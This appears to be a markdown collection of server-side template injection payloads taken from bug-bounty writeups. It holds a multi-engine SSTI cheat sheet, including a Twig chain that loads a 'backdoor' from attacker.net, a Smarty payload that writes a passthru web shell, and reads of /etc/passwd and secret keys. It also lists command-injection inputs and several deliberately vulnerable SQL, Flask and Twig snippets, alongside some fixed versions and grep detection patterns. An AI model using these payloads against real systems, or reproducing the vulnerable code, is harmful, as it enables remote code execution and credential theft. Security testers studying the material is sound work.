# Payloads — ssti

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. - **Author/Published (RSS):** HariHax / Sat, 05 Sep 2026 17:24:43 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{% if %} … {% endif %}
{{invoice.balance|number_format(2)}}
```

## 2. - **Author/Published (RSS):** HariHax / Sat, 05 Sep 2026 17:24:43 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
[hash={{users[0].saas_password}}]
[salt={{users[0].saas_salt}}]
[tok={{users[0].login_token}}]
```

## 3. - **Author/Published (RSS):** Ziyad Walid [ziy4d0x] / Wed, 09 Sep 2026 22:02:36 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
$("#login-form").on("submit", function(e) {
    e.preventDefault();
    var username = $("#email").val();
    var password = $("#pwd").val();
 const invalidKeywords = ['or', 'and', 'union', 'select', '"', "'"];
            for (let keyword of invalidKeywords) {
                if (username.includes(keyword)) {
                    alert('Invalid keywords detected');
                   return false;
                }
            }
    $.ajax({
        url: 'functions.php',
        type: 'POST',
        data: {
            username: username,
            password: password,
            function: "login"
        },
        dataType: 'json',
        success: function(data) {
            if (data.status == "success") {
                if (data.auth_type == 0){
                    window.location = 'dashboard.php';
                }else{
                    window.location = 'dashboard.php';
                }
            } else {
                $("#messagess").html('<div class="alert alert-danger" role="alert">' + data.message + '</div>');
            }
        }
    });
});
```

## 4. Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
127.0.0.1; whoami
127.0.0.1 && id
127.0.0.1 || cat /etc/passwd
```

## 5. Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
{{7*7}}
{{config}}
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

## 6. - **Author/Published (RSS):** Affanhaxor / Sat, 07 Nov 2026 04:35:08 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
user_input = request.form.get("announcement")
rendered = Template(user_input).render()
```

## 7. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
import sqlite3
def search_findings(db_path: str, q: str):
    conn = sqlite3.connect(db_path)
    sql = (
        f"SELECT id, project, title, severity, tool "
        f"FROM findings WHERE title LIKE '%{q}%' OR raw LIKE '%{q}%'"
    )
    rows = conn.execute(sql).fetchall()
    conn.close()
    return rows
```

## 8. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
sql = "SELECT id, project, title, severity, tool FROM findings WHERE title LIKE ?"
rows = conn.execute(sql, (f"%{q}%",)).fetchall()
```

## 9. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
def get_finding(db_path: str, finding_id: int):
    conn = sqlite3.connect(db_path)
    row = conn.execute(
        "SELECT id, project, title, severity, owner, raw FROM findings WHERE id=?",
        (finding_id,),
    ).fetchone()
    conn.close()
    return row
```

## 10. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
import hashlib
import sqlite3
SECRET_KEY = "sk_live_51HxYzScanBoardProdKey"
ADMIN_PASSWORD = "admin123"
def hash_password(password: str) -> str:
    return hashlib.md5(password.encode()).hexdigest()
def login(db_path: str, username: str, password: str):
    ph = hash_password(password)
    conn = sqlite3.connect(db_path)
    row = conn.execute(
        f"SELECT id, username, role FROM users "
        f"WHERE username='{username}' AND password_hash='{ph}'"
    ).fetchone()
    conn.close()
    if not row:
        return None
    return {"token": SECRET_KEY, "user": row}
def get_finding(db_path: str, finding_id: int):
    conn = sqlite3.connect(db_path)
    row = conn.execute(
        "SELECT id, project, title, severity, owner, raw FROM findings WHERE id=?",
        (finding_id,),
    ).fetchone()
    conn.close()
    return row
```

## 11. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
import os
import requests
def read_artifact(base_dir: str, path: str) -> str:
    full = os.path.join(base_dir, path)
    with open(full, "r", encoding="utf-8") as handle:
        return handle.read()
def fetch_tool_report(url: str) -> str:
    response = requests.get(url, timeout=3)
    return response.text[:500]
def render_finding_title(title: str) -> str:
    return f"<html><body><h1>Finding: {title}</h1></body></html>"
```

## 12. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# AI-suggested extras for ScanBoard report export
requests>=2.28
scanboard-semgrep-bridge==0.3.1
nuclei-result-parser>=1.0
```

## 13. AI-Generated Code Security Bugs: A Vibe Coding Case Study - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# fast local greps I run on AI diffs
rg -n "f[\"'].*(SELECT|INSERT|UPDATE|DELETE)|execute\(.*\+|cursor\.execute\(f"
rg -n "innerHTML|dangerouslySetInnerHTML|render_template_string"
rg -n "(api[_-]?key|secret|password|token)\s*=\s*[\"'][^\"']{8,}"
rg -n "hashlib\.(md5|sha1)\(|os\.path\.join\(.*request|requests\.(get|post)\(.*request"
rg -n "eval\(|exec\(|pickle\.loads|yaml\.load\("
```

## 14. WebSec — SSTI (Server Site Template Injection)
- Source: `telegram writeups (verbatim excerpts)`

```
Generic
${{<%[%'"}}%\.
{% debug %}
{7*7}
{{ '7'*7 }}
{2*2}[[7*7]]
<%= 7 * 7 %>
#{3*3}
#{ 3 * 3 }
[[3*3]]
${2*2}
@(3*3)
${= 3*3}
{{= 7*7}}
${{7*7}}
#{7*7}
[=7*7]
{{ request }}
{{self}}
{{dump(app)}}
{{ [] .class.base.subclassesO }}
{{''.class.mro()[l] .subclassesO}}
for c in [1,2,3] %}{{ c,c,c }}{% endfor %}
{{ []._class.base.subclasses_O }}
{{['cat%20/etc/passwd']|filter('system')}}
PHP 
{php}print "Hello"{/php}
{php}$s = file_get_contents('/etc/passwd',NULL, NULL, 0, 100); var_dump($s);{/php}
{{dump(app)}}
{{app.request.server.all|join(',')}}
"{{'/etc/passwd'|file_excerpt(1,30)}}"@
{{_self.env.setCache("ftp://attacker.net:2121")}}{{_self.env.loadTemplate("backdoor")}}
{$smarty.version}
{php}echo id;{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
Python
{% debug %}
{{settings.SECRET_KEY}}
{% import foobar %} = Error
{% import os %}{{os.system('whoami')}}
```

## 15. WebSec — SSTI (Server Site Template Injection)
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
include 'vendor/twig/twig/lib/Twig/Autoloader.php';
$name = $_GET['name'];
Twig_Autoloader::register();
$loader = new Twig_Loader_Array(array(
    'index' => $name,
));
$twig = new Twig_Environment($loader);
try {
    $result = $twig->render('index');
    echo $result;
} catch (Exception $e) {
    echo 'Error: ' . $e->getMessage();
}
?>
```

## 16. WebSec — SSTI (Server Site Template Injection)
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
include 'vendor/twig/twig/lib/Twig/Autoloader.php';
$name = htmlspecialchars($_GET['name'], ENT_QUOTES, 'UTF-8'); // Kullanıcı girdisini temizliyoruz
Twig_Autoloader::register();
$loader = new Twig_Loader_Array(array(
    'index' => 'Hello, {{ name }}!', // Kullanıcı girdisi sadece değişken olarak kullanılıyor
));
$twig = new Twig_Environment($loader);
try {
    $result = $twig->render('index', array('name' => $name)); // Girdi şablona güvenli bir şekilde ekleniyor
    echo $result;
} catch (Exception $e) {
    echo 'Error: ' . $e->getMessage();
}
?>
```

## 17. Understanding Server Side Template Injection (SSTI)
- Source: `telegram writeups (verbatim excerpts)`

```
from flask import Flask, request, render_template_string
app = Flask(__name__)
@app.route("/")
def home():
    user_input = request.args.get("name", "Guest")
    template = f"Hello, {user_input}!"
    return render_template_string(template)
if __name__ == "__main__":
    app.run(debug=True)
```

## 18. Understanding Server Side Template Injection (SSTI)
- Source: `telegram writeups (verbatim excerpts)`

```
from flask import Flask, request, render_template_string, escape
app = Flask(__name__)
@app.route("/")
def home():
    user_input = request.args.get("name", "Guest")
    sanitized_input = escape(user_input)  # Escapes malicious input
    template = f"Hello, {sanitized_input}!"
    return render_template_string(template)
if __name__ == "__main__":
    app.run(debug=True)
```

## 19. Intro:
- Source: `telegram writeups (verbatim excerpts)`

```
<meta property="og:url" content="https://<url>/page?sort={{constructor.constructor('alert(1)')()}}">
```

## 20. - **Author/Published (RSS):** Vigneshkumaroffsec / Wed, 25 Nov 2026 01:12:53 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{{7*7}}      → 49    (Jinja2, Twig)
${7*7}       → 49    (Freemarker, some JSP/EL)
#{7*7}       → 49    (Velocity-style, some engines)
<%= 7*7 %>   → 49    (ERB)
```

## 21. How a Storefront Theme Editor Turned Into SSTI and a $XXXX Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
{% set logo = siteinfo('logo_secure_url') %}
{% if data.media1 %}
  <img src="{{ securemedia(data.media1) }}">
{% endif %}
```

## 22. How a Storefront Theme Editor Turned Into SSTI and a $XXXX Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
<p>MATH-{{ 7*7 }}</p>
<p>CONCAT-{{ 'foo' ~ 'bar' }}</p>
<p>SKU-{{ data.sku }}</p>
<p>SELF-{{ _self }}</p>
```
